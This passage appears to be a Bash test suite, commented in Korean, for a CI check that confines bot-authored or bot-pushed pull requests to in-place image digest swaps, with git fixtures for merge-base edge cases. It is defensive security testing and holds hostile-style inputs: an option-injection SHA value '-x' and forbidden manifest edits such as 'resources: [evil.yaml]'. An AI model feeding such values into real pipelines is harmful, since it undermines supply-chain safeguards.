run_case author-only-bot-id-arg "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=renamed-app[bot]" --arg --author-id --arg "$BOT_ID" \
  "${BAD_LINE_ENV[@]}" "$BAD_LINE_FAIL" '-봇 아님' '-[PASS] 6 AUTHOR'
# VALIDATE_BOT_IDS가 빈 값이면 기본값(VALIDATE_BOT_AUTHORS와 같은 규칙) — 빈 목록으로 읽혀 ID 판정이 꺼지지 않는다
run_case author-only-bot-ids-empty-default "$FIX/positive" 1 --env "$OA" --env 'VALIDATE_BOT_IDS=' \
  --env "PR_AUTHOR=renamed-app[bot]" --env "PR_AUTHOR_ID=$BOT_ID" "${BAD_LINE_ENV[@]}" "$BAD_LINE_FAIL" '-봇 아님' '-[PASS] 6 AUTHOR'
run_case author-only-human-id "$FIX/positive" 0 --env "$OA" --env "PR_AUTHOR=joshua92y" --env "PR_AUTHOR_ID=12345678" \
  "${BAD_LINE_ENV[@]}" "+[PASS] 6 AUTHOR — 작성자 'joshua92y'는 봇 아님" '+계정 ID 12345678도 VALIDATE_BOT_IDS 밖' \
  '+결과(작성자 검사만 실행): PASS' '-[FAIL]'
# PR_AUTHOR_ID는 선택 입력이지만, 주어졌는데 숫자가 아니거나 로그인 없이 ID만 있으면 입력이 어긋난 것이다(fail-closed)
run_case author-only-bad-id "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=joshua92y" --env "PR_AUTHOR_ID=12a" "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR_AUTHOR_ID '12a'가 숫자가 아님" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
run_case author-only-id-without-login "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR_ID=$BOT_ID" \
  "+[FAIL] 6 AUTHOR-input — PR_AUTHOR_ID '$BOT_ID'만 있고 PR_AUTHOR가 비어 있음" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
# 봇 ID 목록에 숫자가 아닌 원소가 있으면 인자 오류(exit 2) — 틀린 목록이 조용히 "봇 없음"으로 읽히지 않게
run_case author-only-bad-bot-ids "$FIX/gitleaks-empty" 2 --env "$OA" --env 'VALIDATE_BOT_IDS=323873425,abc' \
  "+error: VALIDATE_BOT_IDS의 원소는 숫자여야 한다: 'abc'" '-== 검사' '-결과'

# --- 봇 판정 · 이벤트 발신자(계약 「봇 판정의 대상은 PR 작성자와 이벤트 발신자 둘 다다」) --------------------------------------
# App은 저장소 쓰기 권한으로 **사람이 연 PR의 브랜치에 push하고 머지할 수 있다**. 작성자(pull_request.user)가 사람이어도 이벤트
# 발신자(sender — push한 쪽 · 다시 연 쪽)가 봇이면 봇 규칙(PR 전체 = merge-base ↔ head 가 dev digest 제자리 교체뿐)을 적용한다.
# 발신자의 "봇" 정의는 작성자와 같다(로그인 대소문자 무시 · 계정 ID). PR 이벤트에서 발신자가 비면 FAIL(조용한 비활성 금지).
# 워크플로 입력: PR_SENDER = sender.login · PR_SENDER_ID = sender.id (인자 --sender · --sender-id)
SND_HUMAN='joshua92y'
SND_PR_EV='GITHUB_EVENT_NAME=pull_request'
SND_BOT_LOGIN="+봇 판정: 작성자 '$SND_HUMAN'는 봇 아님 · 이벤트 발신자 'jt-ci[bot]'는 봇(로그인이 봇 로그인 목록 안) → 발신자 기준으로 봇 PR로 본다"
SND_LBL="봇 발신자 'jt-ci[bot]'(작성자 '$SND_HUMAN')"
SND_PASS_PREFIX="+[PASS] 6 AUTHOR — 작성자 '$SND_HUMAN'는 봇 아님 — 경로 제한 없음"
BAD_FILE_ENV=(--env "CHANGED_FILES=$DIGEST_FILE"$'\n'"platform/vault/kustomization.yaml" --env "CHANGED_DIFF=$FIX/author/bad-file.diff")
# 사람 작성자 + 봇 발신자(로그인) + 금지 파일 → 봇 규칙으로 FAIL. 봇 판정 줄이 작성자·발신자를 함께 드러낸다
run_case author-only-sender-bot-login "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env 'PR_SENDER=jt-ci[bot]' "${BAD_FILE_ENV[@]}" "$SND_BOT_LOGIN" \
  "+[FAIL] 6 AUTHOR-file — ${SND_LBL}의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
  "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'resources: [evil.yaml]'" \
  '+결과(작성자 검사만 실행): FAIL' "-${SND_PASS_PREFIX:1}" '-[PASS] 6 AUTHOR' "-$SND_MISS"
# 봇 발신자(ID만 — 로그인은 사람처럼 보인다): App 이름을 바꿔도 ID는 그대로다
run_case author-only-sender-bot-id "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env 'PR_SENDER=helpful-human' --env "PR_SENDER_ID=$BOT_ID" "${BAD_LINE_ENV[@]}" \
  "+봇 판정: 작성자 '$SND_HUMAN'는 봇 아님 · 이벤트 발신자 'helpful-human'는 봇(계정 ID $BOT_ID — VALIDATE_BOT_IDS 안) → 발신자 기준으로 봇 PR로 본다" \
  "$BAD_LINE_FAIL" '+결과(작성자 검사만 실행): FAIL' "-${SND_PASS_PREFIX:1}" '-[PASS] 6 AUTHOR'
# 봇 발신자 + 허용된 diff(dev digest 제자리 교체) → 봇 규칙을 **통과**한 PASS(사람 PASS가 아니다)
run_case author-only-sender-bot-ok "$FIX/positive" 0 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env 'PR_SENDER=jt-ci[bot]' --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/ok.diff" "$SND_BOT_LOGIN" \
  "+[PASS] 6 AUTHOR — ${SND_LBL} PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest 값의 제자리 교체" \
  '+결과(작성자 검사만 실행): PASS' '-[FAIL]' "-${SND_PASS_PREFIX:1}"
# 사람 작성자 + 사람 발신자 + 금지된 diff → 제한 없음(PASS). PASS 줄이 발신자도 봇이 아님을 드러낸다
run_case author-only-sender-human "$FIX/positive" 0 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env 'PR_AUTHOR_ID=12345678' --env "PR_SENDER=$SND_HUMAN" --env 'PR_SENDER_ID=12345678' "${BAD_LINE_ENV[@]}" \
  "${SND_PASS_PREFIX}(ruleset·리뷰가 게이트) · 계정 ID 12345678도 VALIDATE_BOT_IDS 밖 · 이벤트 발신자 '$SND_HUMAN'도 봇 아님(계정 ID 12345678도 VALIDATE_BOT_IDS 밖)" \
  '+결과(작성자 검사만 실행): PASS' '-[FAIL]' '-봇 판정:'
# 봇 작성자 + 사람 발신자 → 작성자가 봇이면 발신자와 무관하게 봇 규칙(발신자 판정 줄 없음)
run_case author-only-sender-author-bot "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env 'PR_AUTHOR=jt-ci[bot]' \
  --env "PR_SENDER=$SND_HUMAN" --env 'PR_SENDER_ID=12345678' "${BAD_LINE_ENV[@]}" \
  "$BAD_LINE_FAIL" '+결과(작성자 검사만 실행): FAIL' '-봇 아님' '-봇 판정:' '-[PASS] 6 AUTHOR'
# PR 이벤트(pull_request · pull_request_target · VALIDATE_REQUIRE_AUTHOR=1)인데 발신자가 비면 FAIL — 작성자 누락과 다른 메시지
run_case author-only-sender-missing "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request', VALIDATE_REQUIRE_AUTHOR=0)인데 $SND_MISS" \
  '-PR_AUTHOR가 비어 있음' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
run_case author-only-sender-missing-pr-target "$FIX/positive" 1 --env "$OA" --env 'GITHUB_EVENT_NAME=pull_request_target' \
  --env "PR_AUTHOR=$SND_HUMAN" "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request_target', VALIDATE_REQUIRE_AUTHOR=0)인데 $SND_MISS" \
  '-PR_AUTHOR가 비어 있음' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
run_case author-only-sender-missing-flag "$FIX/positive" 1 --env "$OA" --env 'VALIDATE_REQUIRE_AUTHOR=1' \
  --env "PR_AUTHOR=$SND_HUMAN" "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='', VALIDATE_REQUIRE_AUTHOR=1)인데 $SND_MISS" \
  '-PR_AUTHOR가 비어 있음' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
# 작성자와 발신자가 모두 비면 두 누락을 모두 찍는다(하나만 고치고 다시 돌려야 다른 하나가 보이는 일이 없게)
run_case author-only-sender-both-missing "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request', VALIDATE_REQUIRE_AUTHOR=0)인데 PR_AUTHOR가 비어 있음" \
  "+[FAIL] 6 AUTHOR-input — PR 이벤트(GITHUB_EVENT_NAME='pull_request', VALIDATE_REQUIRE_AUTHOR=0)인데 $SND_MISS" \
  '+PASS 0 · FAIL 2' '+결과(작성자 검사만 실행): FAIL'
# PR_SENDER_ID는 선택 입력 — 주어졌는데 숫자가 아니거나, 발신자 로그인 없이 ID만 있으면 입력이 어긋난 것이다(fail-closed)
run_case author-only-sender-bad-id "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env "PR_SENDER=$SND_HUMAN" --env 'PR_SENDER_ID=12a' "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR_SENDER_ID '12a'가 숫자가 아님(sender.id) — fail-closed" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
run_case author-only-sender-id-without-login "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=$SND_HUMAN" \
  --env "PR_SENDER_ID=$BOT_ID" "${BAD_LINE_ENV[@]}" \
  "+[FAIL] 6 AUTHOR-input — PR_SENDER_ID '$BOT_ID'만 있고 PR_SENDER가 비어 있음 — 발신자 입력이 어긋남(fail-closed)" \
  '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
# 발신자만 있고 작성자가 없으면(PR 이벤트 아님) PR_AUTHOR_ID만 있는 경우와 같이 fail-closed — "대상 없음" PASS로 읽지 않는다
run_case author-only-sender-without-author "$FIX/positive" 1 --env "$OA" --env 'PR_SENDER=jt-ci[bot]' \
  "+[FAIL] 6 AUTHOR-input — 이벤트 발신자(PR_SENDER 'jt-ci[bot]' · PR_SENDER_ID '')만 있고 PR_AUTHOR가 비어 있음 — 작성자 입력이 어긋남(fail-closed)" \
  '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
# 발신자 로그인 비교도 대소문자를 가리지 않는다
run_case author-only-sender-login-case "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --env 'PR_SENDER=Joshuatech-GitApp-1[BOT]' "${BAD_LINE_ENV[@]}" \
  "+봇 판정: 작성자 '$SND_HUMAN'는 봇 아님 · 이벤트 발신자 'Joshuatech-GitApp-1[BOT]'는 봇(로그인이 봇 로그인 목록 안)" \
  "$BAD_LINE_FAIL" "-${SND_PASS_PREFIX:1}" '-[PASS] 6 AUTHOR'
# 인자 --sender · --sender-id 는 PR_SENDER · PR_SENDER_ID와 같은 입력이다(로그인은 사람처럼 보이고 ID로만 봇 — 두 인자가 모두 읽혀야 FAIL)
run_case author-only-sender-arg "$FIX/positive" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
  --arg --sender --arg helpful-human --arg --sender-id --arg "$BOT_ID" "${BAD_LINE_ENV[@]}" \
  "+봇 판정: 작성자 '$SND_HUMAN'는 봇 아님 · 이벤트 발신자 'helpful-human'는 봇(계정 ID $BOT_ID — VALIDATE_BOT_IDS 안)" \
  "$BAD_LINE_FAIL" "-$SND_MISS" "-${SND_PASS_PREFIX:1}" '-[PASS] 6 AUTHOR'

# --- 제자리 교체(계약 판정 규칙 ②) · CHANGED_DIFF 입력 -------------------------------------------------------------------
# git은 붙은 두 줄의 교체를 '-X -Y +Z +W'로 묶어 보여 준다. 쌍은 바로 붙은 -Y/+Z 하나뿐이다 — X는 짝 없는 삭제, W는 짝 없는 추가.
# (kustomization의 digest 줄은 images 항목마다 name 줄을 사이에 두므로 정상 봇 PR에서 이 모양은 나오지 않는다)
IP_DEL='봇 diff: 제자리 교체만 허용 — 짝 없는 삭제 줄(바로 뒤에 추가 줄이 없다) → '
IP_ADD='봇 diff: 제자리 교체만 허용 — 짝 없는 추가 줄(바로 앞에 삭제 줄이 없다) → '
run_case author-only-inplace-grouped "$FIX/positive" 1 --env "$OA" --env "PR_AUTHOR=jt-ci[bot]" \
  --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/grouped.diff" \
  "+[FAIL] 6 AUTHOR-line — ${IP_DEL}'    digest: sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef'" \
  "+[FAIL] 6 AUTHOR-line — ${IP_ADD}'    digest: sha256:2222222222222222222222222222222222222222222222222222222222222222'" \
  "-${IP_DEL}'    digest: sha256:1111" "-${IP_ADD}'    digest: sha256:fedc" '-images[].digest 외 줄' '-[PASS] 6 AUTHOR'
# 도구 없이 돈다: PATH에서 도구 5종(yq·kustomize·kubeconform·gitleaks·helm)이 든 디렉터리를 빼고 돌린다. 남은 PATH에서 못 찾는
# bash·git·dirname·tr·cat은 tests/.tmp/no-tools-bin/ 에 심볼릭 링크로 보탠다(예: ubuntu 러너는 /usr/bin에 yq가 있어 /usr/bin이
# 통째로 빠진다). 새 bash 프로세스로 "도구 0 · git 있음"을 먼저 확인하고, 구성하지 못하면 조용히 건너뛰지 않고 FAIL로 센다.
TOOLFREE_PATH=''; TF_ERR=''
tool_free_path() { # → 전역 TOOLFREE_PATH. 실패하면 TF_ERR에 사유를 두고 1(if 조건 안에서 부르므로 단계마다 실패를 확인한다)
  local d t hit shim="$TMP/no-tools-bin" src
  local -a dirs=() keep=()
  IFS=':' read -r -a dirs <<< "$PATH"
  for d in "${dirs[@]}"; do
    [[ -n $d ]] || continue
    hit=0
    for t in yq kustomize kubeconform gitleaks helm; do
      if [[ -e $d/$t || -e $d/$t.exe ]]; then hit=1; break; fi
    done
    [[ $hit == 1 ]] || keep+=("$d")
  done
  TOOLFREE_PATH=$(IFS=':'; printf '%s' "${keep[*]}")
  mkdir -p "$shim" || { TF_ERR="mkdir $shim 실패"; return 1; }
  for t in bash git dirname tr cat; do
    if (PATH=$TOOLFREE_PATH; command -v "$t") >/dev/null 2>&1; then continue; fi
    src=$(command -v "$t") || { TF_ERR="$t 를 찾을 수 없음"; return 1; }
    ln -s "$src" "$shim/$t" || { TF_ERR="$t 링크 실패"; return 1; }
  done
  TOOLFREE_PATH="$shim${TOOLFREE_PATH:+:$TOOLFREE_PATH}"
  TF_ERR=$(env PATH="$TOOLFREE_PATH" bash -c 'for t in yq kustomize kubeconform gitleaks helm; do
      if command -v "$t" >/dev/null 2>&1; then echo "도구가 남아 있음: $(command -v "$t")"; exit 1; fi
    done
    command -v git >/dev/null 2>&1 || { echo "git 없음"; exit 1; }' 2>&1) || { TF_ERR="확인 실패: ${TF_ERR:-bash 실행 불가}"; return 1; }
}
if any_selected author-only-no-tools; then
  if tool_free_path; then
    run_case author-only-no-tools "$FIX/positive" 0 --env "$OA" --env "PATH=$TOOLFREE_PATH" \
      --env "PR_AUTHOR=jt-ci[bot]" --env "CHANGED_FILES=$DIGEST_FILE" --env "CHANGED_DIFF=$FIX/author/ok.diff" \
      "+[PASS] 6 AUTHOR — 봇 'jt-ci[bot]' PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest" \
      "$OA_MODE" '+결과(작성자 검사만 실행): PASS' "${OA_NOFULL[@]}" '-[FAIL]' '-도구 없음'
  else
    fail_case author-only-no-tools "도구 없는 PATH를 만들 수 없음 — $TF_ERR"
  fi
else
  skip_cases author-only-no-tools
fi

# --- 검사 6 · SHA 입력(VALIDATE_BASE_SHA · VALIDATE_HEAD_SHA): merge-base ↔ HEAD(T047 전제 ③) · fail-closed -------------
# git 이력이 필요하므로 tests/.tmp/mergebase/ 에 임시 git 저장소를 만든다(--root는 저장소 안이어야 한다). 커밋은 -c 로 이름·메일·
# 서명·훅·줄끝 설정을 주고 만든다 — 전역 git 설정을 바꾸지도, 그 영향을 받지도 않는다. 부분 트리라 모두 --only-author로 돌린다.
#
#   c0 ─┬─ c2            main이 앞서감: platform/vault/kustomization.yaml 변경(봇에게 금지된 파일)   ← BASE
#       └─ c1 ─ c1b      PR: dev digest 한 줄(c1) · 이어서 금지된 파일도 고침(c1b)                  ← HEAD
#   c3                    고아 이력(공통 조상 없음)
# 두 점 diff(c2 c1)라면 main 쪽 변경의 역(platform/vault)이 섞여 c1이 FAIL한다 — merge-base(c0) ↔ c1은 digest 한 줄뿐이다.
# mb_build_t2가 c0에서 더 가른다(계약 판정 규칙 ①·④와 입력 분기):
#   c0 ─┬─ cx ─┬─ xmain = merge(cx, cy)            main이 교차 이력을 머지 커밋으로 받음                  ← BASE
#       └─ cy ─┴─ xhead = parents (cx, cy)          또 하나의 머지 커밋, 트리 = (git이 고르는 쪽) + digest ← HEAD
#                                                   → merge-base --all = {cx, cy} 2개
#   c0 ── cr              platform/vault/kustomization.yaml → apps/vault/overlays/dev/kustomization.yaml 이름 변경
MB_REPO="$TMP/mergebase"
MB_BROKEN="$TMP/mergebase-broken"
MB_FILE='apps/demo/overlays/dev/kustomization.yaml'
MB_C0=''; MB_C1=''; MB_C1B=''; MB_C2=''; MB_C3=''
MB_CX=''; MB_CY=''; MB_XMAIN=''; MB_XHEAD=''; MB_CR=''
# tg <저장소> <git 인자>... — 임시 저장소용 git(전역 설정에 기대지도, 바꾸지도 않는다)
tg() {
  local repo=$1; shift
  # gc.auto=0 · maintenance.auto=false: 임시 저장소에서 git이 뒤에서 객체를 pack으로 묶지 않게 한다(merge · commit 뒤의 자동
  # 정리). mb_break는 느슨한 객체 파일 하나를 지워 diff만 실패시키는데, 그 객체가 pack 안에 있으면 지워지지 않는다
  git -c user.name=validate-tests -c user.email=validate-tests@example.invalid -c commit.gpgsign=false \
    -c core.autocrlf=false -c core.hooksPath="$TMP/no-hooks" -c init.defaultBranch=main -c advice.detachedHead=false \
    -c gc.auto=0 -c maintenance.auto=false \
    -C "$repo" "$@"
}
mb_git() { tg "$MB_REPO" "$@"; }
# hex64 <문자 1개> · hex40 <문자 1개> — 그 문자를 64개·40개 이은 값(가짜 digest · 가짜 커밋 ID)
hex64() { local d=$1$1$1$1$1$1$1$1; printf '%s' "$d$d$d$d$d$d$d$d"; }
hex40() { local d=$1$1$1$1$1$1$1$1; printf '%s' "$d$d$d$d$d"; }
mb_kust() { # <digest 문자 1개> — dev overlay kustomization(digest = 그 문자 64개)
  local d=$1$1$1$1$1$1$1$1
  d=$d$d$d$d$d$d$d$d
  printf 'resources:\n  - ../../base\nimages:\n  - name: ghcr.io/example/demo\n    newName: ghcr.io/example/demo\n    digest: sha256:%s\n' "$d" > "$MB_REPO/$MB_FILE"
}
mb_build() { # → 전역 MB_C0·MB_C1·MB_C1B·MB_C2·MB_C3 (if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 실패를 확인한다)
  mkdir -p "$MB_REPO/apps/demo/overlays/dev" "$MB_REPO/platform/vault" || return 1
  mb_git init -q || return 1
  mb_kust a || return 1
  printf 'resources: []\n' > "$MB_REPO/platform/vault/kustomization.yaml" || return 1
  mb_git add -A || return 1
  mb_git commit -q -m c0 || return 1
  MB_C0=$(mb_git rev-parse HEAD) || return 1
  printf 'resources: [evil.yaml]\n' > "$MB_REPO/platform/vault/kustomization.yaml" || return 1
  mb_git commit -q -am c2 || return 1
  MB_C2=$(mb_git rev-parse HEAD) || return 1
  mb_git checkout -q --detach "$MB_C0" || return 1
  mb_kust b || return 1
  mb_git commit -q -am c1 || return 1
  MB_C1=$(mb_git rev-parse HEAD) || return 1
  printf 'resources: [pr-evil.yaml]\n' > "$MB_REPO/platform/vault/kustomization.yaml" || return 1
  mb_git commit -q -am c1b || return 1
  MB_C1B=$(mb_git rev-parse HEAD) || return 1
  mb_git checkout -q --orphan unrelated || return 1
  mb_git commit -q -m c3 || return 1
  MB_C3=$(mb_git rev-parse HEAD) || return 1
}
mb_build_t2() { # → 전역 MB_CX·MB_CY·MB_XMAIN·MB_XHEAD·MB_CR (mb_build 뒤에 — 위 그림의 둘째 부분)
  local p pick t i
  mb_git checkout -q --detach "$MB_C0" || return 1
  printf 'resources: [cx.yaml]\n' > "$MB_REPO/platform/vault/kustomization.yaml" || return 1
  mb_git commit -q -am cx || return 1
  MB_CX=$(mb_git rev-parse HEAD) || return 1
  mb_git checkout -q --detach "$MB_C0" || return 1
  printf 'resources: [cy.yaml]\n' > "$MB_REPO/platform/cy.yaml" || return 1
  mb_git add -A || return 1
  mb_git commit -q -m cy || return 1
  MB_CY=$(mb_git rev-parse HEAD) || return 1
  mb_git checkout -q --detach "$MB_CX" || return 1
  mb_git merge -q --no-ff --no-edit -m xmain "$MB_CY" || return 1
  MB_XMAIN=$(mb_git rev-parse HEAD) || return 1
  # xhead 트리 = git merge-base(하나만)가 고르는 쪽의 트리 + digest 한 줄 — 그 하나로 보면 diff가 깨끗하다(리뷰 F1의 우회 모양).
  # 고르는 쪽은 그래프·날짜로 정해지므로 cx로 만들어 보고 다르면 고른 쪽으로 한 번 다시 만든다(어느 쪽이든 merge-base는 2개다)
  p=$MB_CX
  for i in 1 2; do
    mb_git checkout -q --detach "$p" || return 1
    mb_kust c || return 1
    mb_git add -A || return 1
    t=$(mb_git write-tree) || return 1
    mb_git reset -q --hard || return 1
    MB_XHEAD=$(mb_git commit-tree "$t" -p "$MB_CX" -p "$MB_CY" -m xhead) || return 1
    pick=$(mb_git merge-base "$MB_XMAIN" "$MB_XHEAD") || return 1
    if [[ $pick == "$p" ]]; then break; fi
    p=$pick
  done
  mb_git checkout -q --detach "$MB_C0" || return 1
  mkdir -p "$MB_REPO/apps/vault/overlays/dev" || return 1
  mb_git mv platform/vault/kustomization.yaml apps/vault/overlays/dev/kustomization.yaml || return 1
  mb_git commit -q -m cr || return 1
  MB_CR=$(mb_git rev-parse HEAD) || return 1
}
mb_break() { # 사본에서 c1의 dev kustomization blob을 지운다 → 커밋 해석·merge-base·파일 목록은 되고 diff 본문만 실패한다
  # 객체가 pack 안에 있으면 느슨한 파일을 지워도 남는다(2026-09-30 러너에서 1회 — 어제는 같은 러너에서 네 번 통과했다). 그래서
  # 사본의 pack을 전부 밖으로 옮긴 뒤 느슨한 객체로 풀어 놓고(pack이 저장소 안에 있으면 unpack-objects가 "이미 있다"며 건너뛴다)
  # 그 다음에 지운다. 그래도 남으면 객체 저장 상태를 로그에 남긴다(fail_case 메시지에 실린다)
  local blob p b hold
  cp -R "$MB_REPO" "$MB_BROKEN" || return 1
  blob=$(mb_git rev-parse "$MB_C1:$MB_FILE") || return 1
  hold="$TMP/mergebase-broken-packs"
  mkdir -p "$hold" || return 1
  for p in "$MB_BROKEN"/.git/objects/pack/*.pack; do
    [[ -e $p ]] || continue
    b=${p%.pack}
    mv -f "$b".pack "$hold"/ || return 1
    rm -f "$b".idx "$b".rev "$b".bitmap "$b".promisor "$b".mtimes
    git -C "$MB_BROKEN" unpack-objects -q < "$hold/$(basename "$b").pack" || return 1
  done
  rm -f "$MB_BROKEN/.git/objects/${blob:0:2}/${blob:2}" || return 1
  if git -C "$MB_BROKEN" cat-file -e "$blob" 2>/dev/null; then
    printf 'mb_break: blob %s이 사본에 아직 있다 — count-objects: %s · packs: %s\n' "$blob" \
      "$(git -C "$MB_BROKEN" count-objects -v 2>&1 | tr '\n' ' ')" "$(ls "$MB_BROKEN/.git/objects/pack" 2>&1 | tr '\n' ' ')" >&2
    return 1
  fi
  return 0
}
MB_CASES=(author-mergebase-main-ahead author-mergebase-head-forbidden author-mergebase-unrelated author-mergebase-bad-sha
  author-mergebase-dash-sha author-mergebase-criss-cross author-mergebase-files-fail author-mergebase-no-renames
  author-mergebase-given-files author-mergebase-diff-fails author-only-sender-sha-head-forbidden)
MB_ENV=(--env "$OA" --env "PR_AUTHOR=jt-ci[bot]")
if any_selected "${MB_CASES[@]}"; then
  mkdir -p "$TMP"
  if mb_build 2>"$TMP/mergebase.log" && mb_build_t2 2>>"$TMP/mergebase.log"; then
    # main이 앞서간 PR: 두 점 diff였다면 platform/vault(main 쪽 변경의 역)가 섞여 FAIL — merge-base 기준이면 digest 한 줄뿐이라 PASS
    run_case author-mergebase-main-ahead "$MB_REPO" 0 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1" \
      "+[PASS] 6 AUTHOR — 봇 'jt-ci[bot]' PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest" \
      '+결과(작성자 검사만 실행): PASS' '-[FAIL]' '-platform/vault'
    # merge-base 기준이 PR 자신의 변경은 그대로 본다: head 쪽 금지 파일 변경은 FAIL, main 쪽 줄('resources: [evil.yaml]')은 섞이지 않는다
    run_case author-mergebase-head-forbidden "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1B" \
      "+[FAIL] 6 AUTHOR-file — 봇 'jt-ci[bot]'의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'resources: [pr-evil.yaml]'" \
      "-→ 'resources: [evil.yaml]'" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    # fail-closed: 요약 없이 git의 종료 코드로 끝나지 않고 6 AUTHOR-input FAIL + 요약 + exit 1
    run_case author-mergebase-unrelated "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C3" --env "VALIDATE_HEAD_SHA=$MB_C1" \
      "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — merge-base 계산 실패: 공통 조상 없음" \
      '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    run_case author-mergebase-bad-sha "$MB_REPO" 1 "${MB_ENV[@]}" \
      --env "VALIDATE_BASE_SHA=0123456789abcdef0123456789abcdef01234567" --env "VALIDATE_HEAD_SHA=$MB_C1" \
      "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — VALIDATE_BASE_SHA '0123456789abcdef0123456789abcdef01234567'가 이 저장소의 커밋으로 풀리지 않음" \
      '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    run_case author-mergebase-dash-sha "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=-x" \
      "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — VALIDATE_HEAD_SHA '-x'가 '-'로 시작한다(git 옵션으로 읽힌다)" \
      '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    # 교차 이력(계약 판정 규칙 ①): merge-base가 cx·cy 둘이다. git merge-base(하나만)는 그중 하나를 골라 주고, xhead 트리가 "고른 쪽 +
    # digest 한 줄"이라 그 diff는 깨끗하다 — 실제 머지 결과는 다른 쪽의 변경까지 바꾼다. 하나가 아니면 입력 오류로 FAIL
    run_case author-mergebase-criss-cross "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_XMAIN" --env "VALIDATE_HEAD_SHA=$MB_XHEAD" \
      "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — merge-base가 2개" \
      '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    # 파일 목록 계산 실패: diff.orderFile이 없는 파일을 가리키면 git diff 계열만 죽는다(rev-parse·merge-base는 산다) — 목록이 먼저다
    run_case author-mergebase-files-fail "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1" \
      --env 'GIT_CONFIG_COUNT=1' --env 'GIT_CONFIG_KEY_0=diff.orderFile' --env "GIT_CONFIG_VALUE_0=$TMP/no-such-orderfile" \
      "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — 변경 파일 목록 계산 실패(git diff --name-only merge-base " \
      '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR' '-diff 계산 실패'
    # --no-renames: 금지 파일(platform/vault)을 허용 경로(apps/vault/overlays/dev)로 옮긴 PR. 이름 변경 감지가 켜져 있으면 파일 목록에는
    # 새 경로(허용)만 나오고 diff는 rename 머리줄이 된다 — 끄면 옛 경로가 파일 목록에 드러나고 diff는 삭제 + 추가다
